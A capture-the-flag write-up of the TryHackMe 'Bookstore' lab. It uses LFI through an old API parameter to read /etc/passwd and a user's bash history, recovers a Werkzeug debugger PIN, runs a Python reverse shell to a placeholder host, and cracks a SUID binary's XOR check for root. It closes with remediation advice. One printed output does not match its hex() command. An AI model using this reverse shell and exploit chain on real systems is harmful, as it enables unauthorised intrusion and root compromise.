# Bookstore — TryHackMe (Medium)

**Techniques:** LFI via a legacy API parameter, Werkzeug debugger PIN
recovery, debug console RCE, SUID binary reverse engineering (XOR check)

## Overview

A Flask API serves a book store app on two ports. An old API version still
has an LFI parameter the newer one patched, and an HTML comment on the site
leaks a huge hint: the Werkzeug debugger's PIN is sitting in a user's bash
history. Reading that file through the LFI, unlocking the debug console,
and running a reverse shell payload through it gets a foothold. Root comes
from reverse engineering a small SUID binary with a simple XOR check.

## Recon

```bash
nmap -sC -sV -Pn 10.114.137.207
```

```
22/tcp   ssh     OpenSSH 7.6p1
80/tcp   http    Apache 2.4.29 — "Book Store"
5000/tcp http    Werkzeug 0.14.1 (Python 3.6.9)
```

Two separate web stacks: a static site on 80, and a Flask dev server on
5000 serving an API.

```bash
gobuster dir -u http://10.114.137.207 -w /usr/share/wordlists/dirb/common.txt
```

```
assets, images, javascript, favicon.ico
```

`robots.txt` on port 5000 disallows `/api`:

![robots.txt](images/robots-txt.png)

## Finding the Old API and the LFI Hint

The frontend's `api.js` reveals the API URL scheme and leaves a comment
behind:

![api.js source](images/api-js-source.png)

```
the previous version of the api had a paramter which lead to local file
inclusion vulnerability, glad we now have the new version which is secure.
```

Checking the actual API docs at `:5000/api` shows the current (v2) routes:

![API documentation](images/api-documentation.png)

The comment implies an older, still-reachable v1 route kept the
vulnerable parameter. Fuzzing parameter names against it:

```bash
ffuf -u 'http://10.114.137.207:5000/api/v1/resources/books?FUZZ=1' \
     -w /usr/share/seclists/Discovery/Web-Content/burp-parameter-names.txt
```

`show` comes back as a valid, unfiltered parameter on the old v1 endpoint.

## LFI: Reading Files via `?show=`

```
GET /api/v1/resources/books?show=/etc/passwd
```

![LFI reading /etc/passwd](images/lfi-etc-passwd.png)

Confirms a local user `sid`. Browsing the site further turns up another
hint, this time in an HTML comment on the main page:

![Debugger PIN hint in page source](images/debugger-pin-hint.png)

```
Still Working on this page will add the backend support soon, also the
debugger pin is inside sid's bash history
```

Using the same LFI to read it directly:

```
GET /api/v1/resources/books?show=/home/sid/.bash_history
```

![LFI reading .bash_history](images/lfi-bash-history.png)

```
cd /home/sid
whoami
export WERKZEUG_DEBUG_PIN=123-321-135
echo $WERKZEUG_DEBUG_PIN
python3 /home/sid/api.py
```

`sid` had exported the Werkzeug debugger's PIN into their shell while
testing, and it ended up sitting in plain history.

## Werkzeug Debug Console RCE

The Flask app is running in debug mode, with its interactive console
exposed:

```
http://10.114.137.207:5000/console
```

![Console locked, PIN prompt](images/werkzeug-console.png)

Entering the recovered PIN (`123-321-135`) unlocks it. The Werkzeug debug
console runs arbitrary Python in the context of the running app, which is
enough to pop a reverse shell:

```python
import socket,subprocess,os
s=socket.socket(socket.AF_INET,socket.SOCK_STREAM)
s.connect(("<LHOST>",4444))
os.dup2(s.fileno(),0); os.dup2(s.fileno(),1); os.dup2(s.fileno(),2)
subprocess.call(["/bin/sh","-i"])
```

```bash
nc -lvnp 4444
```

![Reverse shell connecting back](images/reverse-shell.png)

## User Flag

```bash
cat user.txt
```

```
[REDACTED]
```

## Privilege Escalation: SUID Binary Reverse Engineering

```bash
ls -la
```

![SUID try-harder binary alongside user.txt](images/suid-try-harder.png)

```
-rwsrwsr-x 1 root sid  8488  try-harder
```

Root-owned, SUID bit set. Pulling it over with a quick HTTP server and
opening it in gdb:

```bash
python3 -m http.server   # on target
wget http://10.114.137.207:8000/try-harder   # on attacker box
gdb try-harder
disassemble main
```

The logic boils down to: `setuid(0)` runs first (so the process is already
root before the check), then it reads an integer, XORs it against a fixed
constant, XORs that result against another stored value, and compares it
to a hardcoded target. Matching the check drops into `system()`.

Reconstructing the math from the disassembly:

```python
print(hex(0x5dcd21f4 ^ 0x1116 ^ 0x5db3))
```

```
1573743953
```

```bash
./try-harder
# input: 1573743953
id
# uid=0(root) gid=1000(sid) groups=1000(sid)
```

```bash
cat /root/root.txt
```

```
[REDACTED]
```

## Fix It

- Don't leave old, vulnerable API versions reachable once a patched one
  exists. Decommission or firewall off legacy routes entirely.
- Never run a production (or production-like) app with Flask/Werkzeug
  debug mode on. The debug console alone is full RCE for anyone who gets
  the PIN.
- Don't export secrets (debug PINs, tokens, passwords) into a shell
  session that gets logged to history. Clear or avoid persistent history
  for sensitive commands.
- `setuid(0)` at the very start of a SUID binary, before any input
  validation, means any flaw in that validation is a direct root
  compromise. Validate first, elevate
